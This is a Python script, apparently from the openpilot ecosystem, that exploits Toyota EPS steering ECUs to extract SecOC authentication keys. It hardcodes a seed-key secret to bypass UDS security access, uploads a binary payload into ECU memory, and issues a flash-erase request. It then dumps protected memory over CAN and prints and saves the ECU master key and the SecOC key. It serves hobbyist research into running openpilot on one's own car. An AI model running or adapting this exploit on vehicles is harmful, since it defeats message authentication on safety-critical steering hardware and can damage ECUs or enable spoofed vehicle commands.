#!/usr/bin/env python3
"""Extract a Toyota SecOC key using the 2021-2023 hardware exploit.

Adapted from https://github.com/I-CAN-hack/secoc.
"""
import struct
import sys
import tempfile
import time
from pathlib import Path
from subprocess import CalledProcessError, check_output

from Crypto.Cipher import AES

from opendbc.car.isotp import isotp_send
from opendbc.car.structs import CarParams
from opendbc.car.uds import (ACCESS_TYPE, DATA_IDENTIFIER_TYPE, NegativeResponseError, ROUTINE_CONTROL_TYPE,
                             SERVICE_TYPE, SESSION_TYPE, UdsClient)
from panda import Panda

ADDR = 0x7A1
BUS = 0

SEED_KEY_SECRET = bytes.fromhex("f05f36b7d78c03e24ab4faef2a57d044")
DID_201_KEY = b"\x00" * 16
DID_202_IV = b"\x00" * 16

APPLICATION_VERSIONS = {
  b"\x018965B4209000\x00\x00\x00\x00": b"\x01!!!!!!!!!!!!!!!!",  # 2021 RAV4 Prime
  b"\x018965B4221000\x00\x00\x00\x00": b"\x01!!!!!!!!!!!!!!!!",  # 2021 RAV4 Prime alternate EPS calibration
  b"\x018965B4233100\x00\x00\x00\x00": b"\x01!!!!!!!!!!!!!!!!",  # 2023 RAV4 Prime
  b"\x018965B4509100\x00\x00\x00\x00": b"\x01!!!!!!!!!!!!!!!!",  # 2021 Sienna
}

KEY_STRUCT_SIZE = 0x20
CHECKSUM_OFFSET = 0x1D
SECOC_KEY_SIZE = 0x10
SECOC_KEY_OFFSET = 0x0C
EXTRACT_TIMEOUT = 30.0


class ExtractionError(RuntimeError):
  pass


def process_running(pattern: str) -> bool:
  try:
    check_output(["pgrep", "-f", pattern])
    return True
  except (CalledProcessError, FileNotFoundError):
    return False


def get_key_struct(data: bytes, key_no: int) -> bytes:
  return data[key_no * KEY_STRUCT_SIZE:(key_no + 1) * KEY_STRUCT_SIZE]


def verify_checksum(key_struct: bytes) -> bool:
  checksum = ~sum(key_struct[:CHECKSUM_OFFSET]) & 0xFF
  return checksum == key_struct[CHECKSUM_OFFSET]


def get_secoc_key(key_struct: bytes) -> bytes:
  return key_struct[SECOC_KEY_OFFSET:SECOC_KEY_OFFSET + SECOC_KEY_SIZE]


def extract_key() -> int:
  if process_running("openpilot.selfdrive.pandad.pandad") or process_running("openpilot.selfdrive.boardd.boardd"):
    print("Panda service is still running. Stop openpilot before extracting the key.")
    return 1

  try:
    panda = Panda()
  except Exception as exc:
    print(f"Unable to open Panda: {exc}")
    return 1

  panda.set_safety_mode(CarParams.SafetyModel.elm327)
  uds_client = UdsClient(panda, ADDR, ADDR + 8, BUS, timeout=0.1, response_pending_timeout=0.1)

  print("Reading Toyota EPS application version...")
  try:
    app_version = uds_client.read_data_by_identifier(DATA_IDENTIFIER_TYPE.APPLICATION_SOFTWARE_IDENTIFICATION)
  except NegativeResponseError:
    print("Unable to read the application version. Turn ignition ON without READY, then retry.")
    return 1

  print(f"Application version: {app_version!r}")
  if app_version not in APPLICATION_VERSIONS:
    print("Unsupported application version. This exploit only supports:")
    for version, description in (
      (b"\x018965B4209000\x00\x00\x00\x00", "2021 RAV4 Prime"),
      (b"\x018965B4233100\x00\x00\x00\x00", "2023 RAV4 Prime"),
      (b"\x018965B4509100\x00\x00\x00\x00", "2021 Sienna"),
    ):
      print(f"  {version!r}: {description}")
    return 2

  uds_client.diagnostic_session_control(SESSION_TYPE.DEFAULT)
  uds_client.diagnostic_session_control(SESSION_TYPE.EXTENDED_DIAGNOSTIC)
  uds_client.diagnostic_session_control(SESSION_TYPE.PROGRAMMING)

  uds_client.diagnostic_session_control(SESSION_TYPE.DEFAULT)
  uds_client.diagnostic_session_control(SESSION_TYPE.EXTENDED_DIAGNOSTIC)
  bl_version = uds_client.read_data_by_identifier(DATA_IDENTIFIER_TYPE.APPLICATION_SOFTWARE_IDENTIFICATION)
  print(f"Bootloader version: {bl_version!r}")

  if bl_version != APPLICATION_VERSIONS[app_version]:
    print("Unsupported bootloader version.")
    return 2

  uds_client.diagnostic_session_control(SESSION_TYPE.PROGRAMMING)

  seed_payload = b"\x00" * 16
  seed = uds_client.security_access(ACCESS_TYPE.REQUEST_SEED, data_record=seed_payload)
  key = AES.new(SEED_KEY_SECRET, AES.MODE_ECB).decrypt(seed_payload)
  key = AES.new(key, AES.MODE_ECB).encrypt(seed)
  uds_client.security_access(ACCESS_TYPE.SEND_KEY, key)
  print("Security access OK.")

  print("Uploading extraction payload...")
  uds_client.write_data_by_identifier(0x203, b"\x00" * 5)
  uds_client.write_data_by_identifier(0x201, DID_201_KEY)
  uds_client.write_data_by_identifier(0x202, DID_202_IV)

  download_request = b"\x01\x46\x01\x00"
  download_request += struct.pack("!I", 0xFEBF0000)
  download_request += struct.pack("!I", 0x1000)
  uds_client._uds_request(SERVICE_TYPE.REQUEST_DOWNLOAD, data=download_request)

  payload_path = Path(__file__).with_name("tsk_payload.bin")
  payload = payload_path.read_bytes()
  if len(payload) != 0x1000:
    raise ExtractionError(f"Invalid payload length: {len(payload)}")

  chunk_size = 0x400
  for index in range(len(payload) // chunk_size):
    uds_client.transfer_data(index + 1, payload[index * chunk_size:(index + 1) * chunk_size])
  uds_client.request_transfer_exit()

  verify_request = b"\x45\x00" + struct.pack("!I", 0xFEBF0000) + struct.pack("!I", 0x1000)
  uds_client.routine_control(ROUTINE_CONTROL_TYPE.START, 0x10F0, verify_request)
  print("Payload verified.")

  erase_request = b"\x45\x00" + struct.pack("!I", 0xE0000) + struct.pack("!I", 0x8000)
  isotp_send(panda, b"\x31\x01\xFF\x00" + erase_request, ADDR, bus=BUS)

  print("Dumping key material...")
  start = 0xFEBE6E34
  end = 0xFEBE6FF4
  extracted = bytearray()
  dump_path = Path(tempfile.gettempdir()) / f"tsk_data_{start:08x}_{end:08x}.bin"
  deadline = time.monotonic() + EXTRACT_TIMEOUT

  with dump_path.open("wb") as dump_file:
    while start < end:
      if time.monotonic() > deadline:
        raise ExtractionError("Timed out while dumping key material.")

      for addr, *_, data, bus in panda.can_recv():
        if bus != BUS or addr != ADDR + 8:
          continue
        if data == b"\x03\x7f\x31\x78\x00\x00\x00\x00":
          continue

        pointer = struct.unpack("<I", data[:4])[0]
        if (pointer >> 8) != (start & 0xFFFFFF):
          raise ExtractionError("Unexpected address in key dump stream.")

        extracted.extend(data[4:])
        dump_file.write(data[4:])
        dump_file.flush()
        start += 4

  key_1 = get_key_struct(extracted, 1)
  key_4 = get_key_struct(extracted, 4)
  if not verify_checksum(key_1) or not verify_checksum(key_4):
    raise ExtractionError("SecOC key checksum verification failed.")

  print(f"ECU master key: {get_secoc_key(key_1).hex()}")
  print(f"SecOC key: {get_secoc_key(key_4).hex()}")
  print(f"Raw dump: {dump_path}")

  from openpilot.common.params import Params
  Params().put("SecOCKey", get_secoc_key(key_4).hex(), block=True)
  print("SecOCKey saved successfully.")
  return 0


if __name__ == "__main__":
  try:
    sys.exit(extract_key())
  except Exception as exc:
    print(f"TSK extraction error: {exc}")
    sys.exit(3)
